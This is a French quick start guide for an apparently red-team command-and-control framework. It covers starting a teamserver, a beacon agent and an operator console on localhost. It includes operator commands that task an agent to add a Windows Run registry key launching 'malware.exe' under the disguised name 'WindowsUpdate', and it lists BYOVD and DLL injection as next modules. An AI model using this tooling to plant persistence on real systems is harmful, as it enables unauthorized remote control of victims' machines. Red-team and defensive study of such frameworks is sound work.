# Persistence Framework C2 - Quick Start Guide

## 🚀 Démarrage Rapide (5 minutes)

### ÉTAPE 1: Installation des dépendances

```bash
# Créer l'environnement virtuel
python -m venv venv

# Activer (Windows)
venv\Scripts\activate
# ou (Linux/Mac)
source venv/bin/activate

# Installer les paquets
pip install -r requirements.txt
```

### ÉTAPE 2: Démarrer le Teamserver

Ouvrir Un terminal:
```bash
cd server
python main.py
```

**Output attendu:**
```
🚀 Persistence Framework C2 Teamserver démarré
📊 Documentation disponible à: http://localhost:8000/api/docs
```

### ÉTAPE 3: Démarrer l'Agent Beacon

Ouvrir un **nouveau terminal**:
```bash
cd agent
python beacon.py --server http://localhost:8000 --listener listener_1
```

**Output attendu:**
```
Red Team C2 Beacon - Persistence Framework
[*] Registering agent with server...
[+] Agent registered successfully!
[+] Agent ID: 550e8400-e29b-41d4-a716...
[+] Starting beacon loop (interval: 5s, jitter: 0.2)
```

### ÉTAPE 4: Contrôler via Operator Console

Ouvrir un **nouveau terminal**:
```bash
cd operator_console
python cli.py
```

**Commandes interactives:**

```bash
# Voir les agents connectés
operators:~$ agents

# Voir les détails d'un agent
operators:~$ agent-info <AGENT_ID>

# Exécuter une commande de persistence (Run Key)
operators:~$ execute <AGENT_ID> add_run_key \
  '{"subkey": "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
    "value_name": "Persistence", 
    "value_data": "C:\\\\malware.exe"}'

# Voir les tâches
operators:~$ tasks <AGENT_ID>

# Voir les techniques MITRE
operators:~$ mitre

# Vérifier l'état du serveur
operators:~$ health
```

---

## 📊 Architecture Vue d'Ensemble

```
┌─────────────────────────────────────────────────────────────┐
│                    TEAMSERVER (FastAPI)                     │
│  • Port: 8000                                               │
│  • Database: SQLite (c2_framework.db)                       │
│  • Auth: JWT + RBAC                                         │
│  • API Docs: http://localhost:8000/api/docs                │
└───────────────────────┬─────────────────────────────────────┘
                        │
      ┌─────────────────┼─────────────────┐
      │                 │                 │
      ▼                 ▼                 ▼
┌──────────────┐ ┌──────────────┐ ┌──────────────┐
│  Operator    │ │   Beacon     │ │   Beacon     │
│  Console     │ │   Agent 1    │ │   Agent 2    │
│  (CLI)       │ │  (Windows)   │ │  (Windows)   │
└──────────────┘ └──────────────┘ └──────────────┘
```

---

## ✅ Vérifier que tout fonctionne

### Test 1: Santé du serveur

```bash
curl http://localhost:8000/api/health
```

**Résultat attendu:**
```json
{
  "status": "healthy",
  "timestamp": "2024-01-01T12:00:00",
  "agents": {
    "total": 1,
    "alive": 1,
    "dead": 0
  }
}
```

### Test 2: Voir les agents via API

```bash
curl http://localhost:8000/api/agents/
```

### Test 3: Exécuter un test de chiffrement

```bash
curl -X POST http://localhost:8000/api/test/encrypt \
  -H "Content-Type: application/json" \
  -d '{"plaintext": "Hello Red Team"}'
```

---

## 🎯 Exemple Complet: Persistence via Registry

### Scénario:
1. Lancer le Teamserver
2. Lancer le Beacon Agent
3. Depuis l'Operator Console, ajouter une clé Run pour la persistence

### Étapes:

**Terminal 1 - Teamserver:**
```bash
cd server
python main.py
# Laisse tourner...
```

**Terminal 2 - Beacon:**
```bash
cd agent
python beacon.py
# L'agent s'enregistre et entre en boucle de beacon
[+] Agent registered successfully!
[+] Agent ID: 550e8400-e29b...
```

**Terminal 3 - Operator:**
```bash
cd operator_console
python cli.py

# Lister les agents
> agents
# Résultat: Agent 1 (HOSTNAME) alif

# Enregistrer une clé Run
> execute 550e8400-e29b add_run_key \
  '{"subkey": "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
    "value_name": "WindowsUpdate", "value_data": "C:\\\\malware"}'
# Résultat: Task queued

# Voir les tâches
> tasks 550e8400-e29b
# Résultat: Task exécutée

# Voir les techniques MITRE
> mitre
# Résultat: T1547.001 - Boot or Logon Initialization Items
```

---

## 🔧 Configuration Commune

### Changer le port du serveur

```bash
cd server
python main.py 9000  # Utilise le port 9000
```

### Changer l'intervalle de beacon

```bash
cd agent
python beacon.py --server http://localhost:8000 --interval 10 --jitter 0.3
```

### Afficher la documentation API

**Browser:** http://localhost:8000/api/docs

---

## 🛠 Troubleshooting

### Erreur: "Address already in use"
Le port 8000 est déjà utilisé. Utiliser un autre port:
```bash
python main.py 8001
```

### Erreur: "Connection refused" 
Le serveur n'est pas en cours d'exécution. Vérifier que le Terminal Teamserver est actif.

### Erreur: "ModuleNotFoundError"
Les dépendances ne sont pas installées:
```bash
pip install -r requirements.txt
```

### Agent ne s'enregistre pas
1. Vérifier que le serveur écoute: `curl http://localhost:8000/`
2. Vérifier l'URL du serveur dans le beacon
3. Vérifier les logs du serveur

---

## 📚 Ressources Supplémentaires

- **Documentation complète:** [README.md](README.md)
- **API Docs (Swagger):** http://localhost:8000/api/docs
- **Test suite:** `python test_framework.py`
- **Configuration:** [config.py](config.py)

---

## ⚻ Prochaines Étapes

Après le démarrage rapide, vous pouvez:

1. **Ajouter plus de techniques de persistence:**
   - Éditer [agent/beacon.py](agent/beacon.py)
   - Ajouter des méthodes `cmd_*`

2. **Personnaliser les profils C2:**
   - Éditer [server/models/listener.py](server/models/listener.py)
   - Définir des profils Malleable

3. **Implémenter des modules avancés:**
   - BYOVD (Bring Your Own Vulnerable Driver)
   - DLL Injection
   - Offlineigistry

4. **Générer des rapports MITRE:**
   - Utiliser [server/modules/mitre_mapper.py](server/modules/mitre_mapper.py)
   - Exporter en JSON/HTML

---

## 💬 Aide

Pour plus d'aide ou pour signaler des problèmes:
1. Vérifier le README.md
2. Consulter la documentation API
3. Exécuter le test suite

Bonne chance! 🚀
